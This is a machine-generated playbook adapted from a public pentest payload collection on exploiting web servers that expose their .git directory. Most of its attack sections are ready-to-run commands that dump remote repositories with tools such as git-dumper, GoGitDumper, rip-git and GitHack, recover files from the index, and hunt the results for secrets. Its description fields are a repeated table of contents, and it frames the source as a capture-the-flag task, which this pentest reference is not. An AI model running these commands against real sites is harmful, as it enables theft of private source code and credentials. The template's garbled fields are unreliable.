# Git

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC781050B51A6370`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Source Code Management/Git.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Source%20Code%20Management/Git.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

Methodology Recovering file contents from .git/logs/HEAD Recovering file contents from .git/index Tools Automatic recovery git-dumper.py diggit.py GoGitDumper rip-git GitHack GitTools Harvesting secrets noseyparker trufflehog Yar Gitrob Gitleaks References

## Concept

Methodology Recovering file contents from .git/logs/HEAD Recovering file contents from .git/index Tools Automatic recovery git-dumper.py diggit.py GoGitDumper rip-git GitHack GitTools Harvesting secrets noseyparker trufflehog Yar Gitrob Gitleaks References

## Objective

Reproduce the documented solution for Git and recover the flag.

## Prerequisites

- Install: pip3 install gin; pip install -r requirements.txt; go get github.com/c-sto/gogitdumper

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recovering file contents from .git/index
- Recovering file contents from .git/index (command 2)
- git-dumper.py
- diggit.py

## Tools

wget, python, strings, file, git, docker

## Phases

### exploitation: Recovering file contents from .git/index

Use the git index file parser (python3). Recover name and sha1 hash of every file listed in the index, and use the same process above to recover the file.

```bash
pip3 install gin
gin ~/git-repo/.git/index
```

### exploitation: Recovering file contents from .git/index (command 2)

Use the git index file parser (python3). Recover name and sha1 hash of every file listed in the index, and use the same process above to recover the file.

```bash
gin .git/index | egrep -e "name|sha1"
name = AWS Amazon Bucket S3/README.md
sha1 = 862a3e58d138d6809405aa062249487bee074b98

name = CRLF injection/README.md
sha1 = d7ef4d77741c38b6d3806e0c6a57bf1090eec141
```

### exfiltration: git-dumper.py

arthaud/git-dumper

```bash
pip install -r requirements.txt
./git-dumper.py http://web.site/.git ~/website
```

### analysis: diggit.py

bl4de/security-tools/diggit u is remote path, where .git folder exists t is path to local folder with dummy Git repository and where blob content (files) are saved with their real names (cd /path/to/temp/folder && git init) o is a hash of particular Git object to download

```bash
./diggit.py -u remote_git_repo -t temp_folder -o object_hash [-r=True]
./diggit.py -u http://web.site -t /path/to/temp/folder/ -o d60fbeed6db32865a1f01bb9e485755f085f51c1
```

### exfiltration: GoGitDumper

c-sto/gogitdumper

```bash
go get github.com/c-sto/gogitdumper
gogitdumper -u http://web.site/.git/ -o yourdecideddir/.git/
git log
git checkout
```

### analysis: rip-git

kost/dvcs-ripper

```bash
perl rip-git.pl -v -u "http://web.site/.git/"

git cat-file -p 07603070376d63d911f608120eb4b5489b507692
tree 5dae937a49acc7c2668f5bcde2a9fd07fc382fe2
parent 15ca375e54f056a576905b41a417b413c57df6eb
author Michael  1489389105 +0000
committer Michael  1489389105 +0000

git cat-file -p 5dae937a49acc7c2668f5bcde2a9fd07fc382fe2
```

### analysis: GitHack

lijiejie/GitHack

```bash
GitHack.py http://web.site/.git/
```

### analysis: GitTools

internetwache/GitTools

```bash
./gitdumper.sh http://target.tld/.git/ /tmp/destdir
git checkout -- .
```

### analysis: noseyparker

praetorian-inc/noseyparker - Nosey Parker is a command-line tool that finds secrets and sensitive information in textual data and Git history.

```bash
git clone https://github.com/trufflesecurity/test_keys
docker run -v "$PWD":/scan ghcr.io/praetorian-inc/noseyparker:latest scan --datastore datastore.np ./test_keys/
docker run -v "$PWD":/scan ghcr.io/praetorian-inc/noseyparker:latest report --color always
noseyparker scan --datastore np.noseyparker --git-url https://github.com/praetorian-inc/noseyparker
noseyparker scan --datastore np.noseyparker --github-user octocat
```

### analysis: trufflehog

Searches through git repositories for high entropy strings and secrets, digging deep into commit history.

```bash
pip install truffleHog
truffleHog --regex --entropy=False https://github.com/trufflesecurity/trufflehog.git
```

### analysis: Yar

Searches through users/organizations git repositories for secrets either by regex, entropy or both. Inspired by the infamous truffleHog.

```bash
go get github.com/nielsing/yar # https://github.com/nielsing/yar
yar -o orgname --both
```

### analysis: Gitrob

Gitrob is a tool to help find potentially sensitive files pushed to public repositories on Github. Gitrob will clone repositories belonging to a user or organization down to a configurable depth and iterate through the commit history and flag files that match signatures for potentially sensitive files.

```bash
go get github.com/michenriksen/gitrob # https://github.com/michenriksen/gitrob
export GITROB_ACCESS_TOKEN=deadbeefdeadbeefdeadbeefdeadbeefdeadbeef
gitrob [options] target [target2] ... [targetN]
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Source Code Management/Git.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Source%20Code%20Management/Git.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
